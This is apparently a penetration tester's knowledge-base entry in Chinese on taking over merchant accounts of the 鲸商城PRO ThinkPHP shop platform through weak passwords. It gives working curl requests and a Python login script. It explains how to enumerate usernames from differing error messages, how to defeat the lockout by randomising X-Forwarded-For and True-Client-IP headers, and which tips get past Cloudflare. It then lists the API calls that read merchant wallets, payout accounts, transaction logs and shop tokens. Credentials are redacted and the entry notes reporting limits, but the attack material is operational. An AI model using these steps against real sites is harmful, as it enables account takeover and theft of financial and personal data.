# 鲸商城PRO 商户端弱口令 → merchant_token 接管（两实例实测）

产品：鲸商城PRO（ThinkPHP 商城，商户端 API 前缀 `/merchantApi`）。
入口：`POST /merchantApi/user/login`（application/json）。
- 实例A（2026-11-08）：镜像商户域 `m.<domain>` 命中，token 在主站 `f.<domain>` 通用。
- 实例B（2026-11-12）：主站 `f.<domain>` **直接命中**，同一账号体系、同一套 `/merchantApi`，影响为单商户账号接管。

> 凭据与个人信息均已脱敏：`<MERCHANT_USER>` / `<PWD>` / `<MERCHANT_TOKEN>` / `<SHOP_TOKEN>` / `<MOBILE>` / `<CONTACT>`。
> 关联前置条目：kb 611（用户名存在性 oracle）、kb 600（登录失败锁定按 XFF 计数 → 无限爆破）。
> 本条记录「命中之后如何用 token 完成接管」以及判据，不重复爆破细节。

## 1. 前置条件（缺一不可）

1. **商户名已枚举**：`POST /merchantApi/user/forget {"username":"<候选>"}`
   - `msg=用户名不存在` → 无此账号
   - `msg=密码不能少于6位` / `msg=手机验证码不正确` → 账号存在（继续用它当爆破用户名）
2. **限流已被绕过**：失败计数取客户端可控头。固定 `X-Forwarded-For` 第 7 次起返回「操作频繁请10分钟后重试」；
   逐请求随机 `X-Forwarded-For` 后恢复普通失败文案。
   **实例B 另证 `True-Client-IP` 同样参与计数**，建议两个头都逐发随机（见 kb 600）。
   校准数据（实例B，18 发，随机 `True-Client-IP` + 随机 `X-Forwarded-For`）：
   18/18 HTTP 200 / 58B「用户名或密码不正确」，零次 61B 限流；固定头的历史对照第 7 发即 61B。
3. **能直连源站**：目标在 Cloudflare 后，`curl --noproxy '*'` + 浏览器 UA，间隔 ≥3.5s 避免 1015。
4. **字典含「账号名派生口令」**：这类自有/营销商户常把口令设为账号名 + 固定数字后缀，
   实例B 的命中项即「账号名 + 3 位数字后缀」，实例A 亦属同类派生。

## 2. 登录请求与判据

```bash
curl -s --noproxy '*' -X POST 'https://<HOST>/merchantApi/user/login' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: <RANDOM_PUBLIC_IP>' \
  -H 'True-Client-IP: <RANDOM_PUBLIC_IP>' \
  --data '{"username":"<MERCHANT_USER>","password":"<PWD>"}'
```

**成功**（HTTP 200）：
```json
{"code":1,"msg":"登录成功","time":<ts>,
 "data":{"merchant_token":"<MERCHANT_TOKEN>"}}
```

**失败**（HTTP 200）：
```json
{"code":0,"msg":"用户名或密码不正确","data":null}
```

**限流**（HTTP 200）：
```json
{"code":500,"msg":"操作频繁请10分钟后重试"}
```

判据只有一条：`code=1` + `msg=登录成功` + `data.merchant_token` 非空。
失败/成功/限流**都是 HTTP 200**，别只看状态码；区分看 msg 与 `data` 是否为 null。

响应体积随部署与语言包变化，**不要硬编码**：

| 部署 | 失败 | 成功 | 限流 |
|---|---|---|---|
| 实例A `m.*` | 76B | 114B | — |
| 实例B `f.*` | 58B | 106B | 61B |

体积只可作为「同一部署内」的快速分流信号（实例B：58/106/61 三态），跨站点不可移植。

## 3. 跨域复用

镜像站（商户 H5/商户端 `m.*`）签发的 `merchant_token` **在主站 `f.*` 的 `/merchantApi` 同样生效**，
即两边共用同一账号体系、同一商户行。所有商户端接口都用同一个头：

```
Merchant-Token: <MERCHANT_TOKEN>
Content-Type: application/json
```

实例B 说明：主站 `f.*` 自身也可直接登录命中，无需先打镜像域；跨域复用是「多一个验证/备用通道」，不是前提。

### 3.1 商户档案
```
POST /merchantApi/user/userinfo HTTP/1.1
Host: <HOST>
Content-Type: application/json
Merchant-Token: <MERCHANT_TOKEN>

{}
```
回显（实例A 2222B / 实例B 1527B）：
```json
{"code":1,"msg":"success","data":{
  "id":<N>,"mobile":"<MOBILE>","username":"<MERCHANT_USER>","contact_qq":"<CONTACT>",
  "token":"<SHOP_TOKEN>","safe_mode":0,"sell_count":<N>}}
```
`token` 是关键二级凭据：商户店铺对外 token，可直接用于买家端 `/shopApi/Shop/*`（商品枚举、
卡密明文等，见 kb 751 一类的面），`safe_mode=0` 说明未开安全模式。

### 3.2 资金面（钱包 / 收款账户 / 余额流水）
```
POST /merchantApi/user/wallet   {"":""}
POST /merchantApi/user/moneyLog {"current":1,"pageSize":10}
```
读取：余额、收款账户（realname / realcard / alipay_loginid / alipay_qrcode）、流水（含真实订单号）。
报告里给出流水条数与金额区间，不要贴原始账号。

### 3.3 订单与登录日志
```
POST /merchantApi/order/list    {"current":1,"pageSize":5}
POST /merchantApi/user/loginLog {"current":1,"pageSize":10}
```
- `order/list`：实例B 返回 `{"code":1,"data":{"total":0,"list":[]}}`（该账号当前无订单，接口本身鉴权通过）。
- `loginLog`：返回登录 IP/省份，可判断账号是否真人运营、有无异地异常登录。

### 3.4 影响边界（重要）
订单类接口按 **token 作用域**：用 A 商户 token 查询 B 商户的 `trade_no` 返回「订单不存在」。
因此命中即「单商户账号接管」，**不构成跨商户横向**，不要据此声称可读全站订单。
若目标是全站控制，需另走后台上游面（如 `/index.php/adminApi/*`，见 kb 600/1235）。

## 4. 最小复现脚本骨架

```python
import json, random, requests
S = requests.Session(); S.trust_env = False          # 等同 --noproxy '*'

def rand_ip():
    return ".".join(str(random.randint(11, 223)) for _ in range(4))

def try_login(host, user, pwd):
    r = S.post(f"https://{host}/merchantApi/user/login",
               headers={"Content-Type": "application/json",
                        "X-Forwarded-For": rand_ip(),
                        "True-Client-IP": rand_ip()},
               data=json.dumps({"username": user, "password": pwd}), timeout=15)
    j = r.json()
    if j.get("code") == 1 and j.get("data", {}).get("merchant_token"):
        return j["data"]["merchant_token"]
    return None

def userinfo(host, tok):
    r = S.post(f"https://{host}/merchantApi/user/userinfo",
               headers={"Content-Type": "application/json", "Merchant-Token": tok},
               data="{}", timeout=15)
    return r.json()

tok = try_login("<HOST>", "<MERCHANT_USER>", "<PWD>")
if tok:
    print("token ok:", json.dumps(userinfo("<HOST>", tok), ensure_ascii=False)[:300])
```
节流：每次请求 `time.sleep(3.5)`，并发 1–2 路；不要并发抢同一账号（可能触发顶号）。

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 58–76B `用户名或密码不正确` | 口令不对（绝大多数）。先确认用户名存在，再换字典 |
| 61B `操作频繁请10分钟后重试` | 同一 XFF/True-Client-IP 打满 7 次；两发头都改随机（见 kb 600） |
| 403 / `cf-mitigated: challenge` | 走了代理或 UA 可疑；`--noproxy '*'` 直连 + 浏览器 UA |
| 1015 / 429 | 出口速率过高；拉长间隔或换出口 |
| 200 但 `msg` 为参数错误 | Content-Type 非 json，或路径大小写不对（`/merchantApi` 区分大小写） |
| token 在另一域名 userinfo 失败 | 该部署会话表按域名隔离，回到签发域名内验证 |
| token 有效但 order/list total=0 或指定 trade_no「订单不存在」 | 接口按 token 作用域，属正常，不是 token 失效 |

## 6. 结论

- 商户端弱口令 = 直接接管该商户账号（经营数据 + 资金流水 + 收款账户 + 店铺 token），不只是「能登录」。
- 限流的唯一依赖是客户端可控头（`X-Forwarded-For`，部分部署还认 `True-Client-IP`），随机化即可无限量喷洒。
- 同一 token 可跨镜像/主站通用，一次命中覆盖两个入口，扩大影响面与验证冗余。
- 影响边界为单商户接管：订单接口按 token 自作用域，不构成跨商户横向。
- 记录建议：只写「商户行 id、流水条数、是否含收款账户、safe_mode」，不写手机全号、卡号、真实姓名、token 原值。